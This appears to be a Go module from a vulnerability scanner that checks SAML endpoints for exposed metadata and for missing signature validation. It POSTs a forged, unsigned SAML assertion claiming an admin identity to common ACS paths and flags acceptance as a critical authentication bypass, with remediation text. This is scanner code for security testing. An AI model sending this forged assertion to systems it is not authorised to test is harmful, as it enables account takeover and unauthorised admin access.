package vuln

// SAMLTester (v4 G2b, register H-85): the SAML checks that are verifiable
// on-box. Full signature-wrapping (XSW) attacks need IdP metadata and a
// signing oracle; what IS verifiable:
//
//   - metadata exposure: /saml/metadata returning entity information
//   - unsigned-response acceptance differential: the ACS answers an
//     UNSIGNED response differently from a MALFORMED one - the differential
//     proves signature validation is absent (a hardened ACS rejects both)
//   - SAMLRequest/SAMLResponse reflection in errors (verbose binding errors)

import (
	"context"
	"encoding/base64"
	"fmt"
	"regexp"
	"strings"

	"github.com/IloveSinigang666/zerqon/internal/brain"
	"github.com/IloveSinigang666/zerqon/internal/core"
)

type SAMLTester struct{}

func (SAMLTester) Name() string       { return "saml" }
func (SAMLTester) MinMode() core.Mode { return core.ModeActive }

var samlACSEndpoints = []string{"/saml/acs", "/saml/SSO", "/saml/acs/post", "/api/saml/acs"}
var samlMetadataPaths = []string{"/saml/metadata", "/metadata", "/saml/metadata.xml"}
var samlEntityRe = regexp.MustCompile(`(?i)entityID="([^"]+)"`)

func (SAMLTester) Run(ctx context.Context, mc *core.ModuleContext) error {
	base, err := core.BaseURL(mc.Settings.Target)
	if err != nil {
		return err
	}

	// metadata exposure (info-level: provider surface mapped)
	for _, p := range samlMetadataPaths {
		if !mc.CanRequest(ctx) {
			return nil
		}
		resp, ferr := mc.FetchScoped(ctx, strings.TrimRight(base, "/")+p)
		if ferr == nil && resp.Status == 200 && strings.Contains(resp.Body, "entityID") {
			entity := ""
			if m := samlEntityRe.FindStringSubmatch(resp.Body); m != nil {
				entity = m[1]
			}
			brain.Reason(mc, "probe", fmt.Sprintf("saml: metadata exposed at %s (entity %q)", p, entity))
			break
		}
	}

	// unsigned-vs-malformed differential on the ACS
	for _, p := range samlACSEndpoints {
		if !mc.CanRequest(ctx) {
			return nil
		}
		acs := strings.TrimRight(base, "/") + p
		// malformed: not base64, not XML - every validator rejects this
		malformed := base64.StdEncoding.EncodeToString([]byte("zq-not-xml-not-saml"))
		mResp, mErr := mc.Client.Do(ctx, "POST", acs, []byte("SAMLResponse="+malformed),
			map[string]string{"Content-Type": "application/x-www-form-urlencoded"})
		if mErr != nil {
			continue
		}
		// unsigned: well-formed XML, assertion without a signature element
		unsignedXML := `<?xml version="1.0"?><samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" ID="zq1" Version="2.0"><saml:Assertion ID="zqa1"><saml:Subject><saml:NameID>admin@target</saml:NameID></saml:Subject><saml:AttributeStatement><saml:Attribute Name="role"><saml:AttributeValue>admin</saml:AttributeValue></saml:Attribute></saml:AttributeStatement></saml:Assertion></samlp:Response>`
		unsigned := base64.StdEncoding.EncodeToString([]byte(unsignedXML))
		uResp, uErr := mc.Client.Do(ctx, "POST", acs, []byte("SAMLResponse="+unsigned),
			map[string]string{"Content-Type": "application/x-www-form-urlencoded"})
		if uErr != nil {
			continue
		}
		// the differential: malformed is REJECTED (4xx/5xx or error page),
		// unsigned is ACCEPTED (2xx or a non-error application page) -
		// signature validation is absent
		malformedRejected := mResp.Status >= 400 || strings.Contains(strings.ToLower(mResp.Body), "invalid")
		unsignedAccepted := uResp.Status < 400 && !strings.Contains(strings.ToLower(uResp.Body), "invalid") &&
			!strings.Contains(strings.ToLower(uResp.Body), "signature")
		if malformedRejected && unsignedAccepted {
			brain.Reason(mc, "conclusion", fmt.Sprintf("saml: %s accepts an UNSIGNED assertion while rejecting malformed input - signature validation absent", acs))
			if err := mc.AddFinding(ctx, &core.Candidate{
				Title:       fmt.Sprintf("SAML response accepted without signature validation - %s", p),
				Severity:    core.SevCritical,
				Asset:       p, URL: acs, Kind: "saml-unsigned-accepted",
				Description: fmt.Sprintf("The ACS at %s rejects malformed input (HTTP %d) but ACCEPTS a well-formed SAML response carrying NO signature (HTTP %d). Anyone can POST an assertion naming any identity - full authentication bypass. The differential (malformed rejected, unsigned accepted) proves the validator parses but never verifies.", acs, mResp.Status, uResp.Status),
				Remediation: "Require and verify the assertion signature against pinned IdP certificates; enforce conditions (NotBefore/NotOnOrAfter, Audience); reject responses without a signed assertion.",
				Prior:       0.85, Deterministic: true,
				Baseline: &core.Probe{Status: mResp.Status, Body: mResp.Body},
				Payload:  &core.Probe{Status: uResp.Status, Headers: uResp.Headers, Body: uResp.Body},
				Resend: func(rctx context.Context) (*core.Probe, error) {
					return mc.Client.Do(rctx, "POST", acs, []byte("SAMLResponse="+unsigned),
						map[string]string{"Content-Type": "application/x-www-form-urlencoded"})
				},
				Reasoning: []string{
					fmt.Sprintf("observation: malformed rejected (%d), unsigned well-formed accepted (%d)", mResp.Status, uResp.Status),
					"conclusion: signature validation absent - authentication bypass",
				},
			}); err != nil {
				return err
			}
			return nil
		}
		brain.Reason(mc, "belief", fmt.Sprintf("saml: %s treats malformed and unsigned alike (%d/%d) - validator present", acs, mResp.Status, uResp.Status))
	}
	mc.Logf("saml: no verifiable gap across %d ACS path(s)", len(samlACSEndpoints))
	return nil
}
